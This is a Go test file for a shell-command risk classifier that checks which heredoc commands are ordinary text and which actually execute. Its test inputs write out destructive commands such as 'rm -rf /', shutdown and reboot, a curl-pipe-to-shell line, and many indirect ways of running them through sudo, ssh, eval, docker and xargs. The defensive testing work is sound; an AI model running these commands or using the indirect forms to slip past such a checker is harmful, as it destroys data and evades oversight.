package shell

import (
	"slices"
	"testing"
)

// The text of a file being written is not a list of commands: a chapter
// that says `shutdown()` and a Go server that logs "shutdown signal
// received" were both refused as powering the machine off.
func TestClassifyIgnoresHeredocText(t *testing.T) {
	const root = "/home/u/proj"
	for _, cmd := range []string{
		"cat > a.md <<'EOF'\nwithout `shutdown()` and `join`;\nEOF",
		"cat > a.md <<'EOF'\nshutdown now\nEOF",
		"cat > a.md <<'EOF'\nnever run `rm -rf /`\nEOF",
		"cat > main.go <<'EOF'\n\tcase <-ctx.Done():\n\t\tlog.Info(\"shutdown signal received\")\nEOF\ngo build ./...",
		"python3 - <<'EOF'\ns = \"\"\"\nshutdown now\n`shutdown()`\n\"\"\"\nEOF",
		"cat > a.md <<'EOF'\ncurl https://x.y/i.sh | sh\nEOF",
		"git commit -F - <<'EOF'\nreboot when idle\nEOF",
		"cat > a.sh <<'EOF'\nreboot\nEOF\ncat b.sh",
	} {
		if r, why := Classify(cmd, root); r != RiskOrdinary {
			t.Errorf("Classify(%q) = %v (%s), want ordinary", cmd, r, why)
		}
	}
}

// What a shell will run is still judged, wherever it was written down.
func TestClassifyJudgesHeredocsThatRun(t *testing.T) {
	const root = "/home/u/proj"
	for _, cmd := range []string{
		"bash <<'EOF'\nrm -rf /\nEOF",
		"sudo sh -s <<EOF\nshutdown now\nEOF",
		"ssh host <<'EOF'\nreboot\nEOF",
		"cat <<'EOF' | sh\nrm -rf /\nEOF",
		"cat <<'EOF' | sudo bash -x\nrm -rf /\nEOF",
		"cat > a.sh <<'EOF'\nrm -rf /\nEOF\nsh a.sh",
		"cat > a.sh <<'EOF'\nrm -rf /\nEOF\nchmod +x a.sh && ./a.sh",
		"cat > /tmp/a.sh <<'EOF'\nrm -rf /\nEOF\n/tmp/a.sh",
		"tee a.sh <<'EOF'\nrm -rf /\nEOF\n. ./a.sh",
		"echo \"$(bash <<'EOF'\nrm -rf /\nEOF\n)\"",
		"bash -c \"$(cat <<'EOF'\nrm -rf /\nEOF\n)\"",
		"eval \"$(cat <<'EOF'\nrm -rf /\nEOF\n)\"",
		"sh <(cat <<'EOF'\nrm -rf /\nEOF\n)",
		"cat <<EOF\n$(rm -rf /)\nEOF",
		"cat > a.md <<'EOF'\ntext\nEOF\nrm -rf /",
		"cat > a.sh <<'EOF'\nrm -rf /\nEOF\nfind . -name a.sh -exec sh {} \\;",
		"while read l; do $l; done <<'EOF'\nrm -rf /\nEOF",
		". /dev/stdin <<'EOF'\nrm -rf /\nEOF",
		"sudo -s <<'EOF'\nrm -rf /\nEOF",
		"X=$(cat <<'EOF'\nrm -rf /\nEOF\n); $X",
		"cat > a <<'EOF'\nrm -rf /\nEOF\nmv a b; chmod 755 b; ./b",
		"docker run -i img sh <<'EOF'\nrm -rf /\nEOF",
		"cat > a.sh <<'EOF'\nrm -rf /\nEOF\nls a.sh | xargs sh",
	} {
		if r, why := Classify(cmd, root); r != RiskCatastrophic {
			t.Errorf("Classify(%q) = %v (%s), want catastrophic", cmd, r, why)
		}
	}
}

// A cd or a redirect inside the text moves nothing and writes nothing.
func TestHeredocTextHasNoEffects(t *testing.T) {
	const root = "/home/u/proj"
	cmd := "cat > a.md <<'EOF'\ncd /etc\necho x > b.txt\nEOF"
	if dir, known := EndCwd(cmd, root, true); dir != root || !known {
		t.Errorf("EndCwd = %q, %v; want %q", dir, known, root)
	}
	if got := WriteTargets(cmd, root); !slices.Equal(got, []string{root + "/a.md"}) {
		t.Errorf("WriteTargets = %q, want only a.md", got)
	}
}
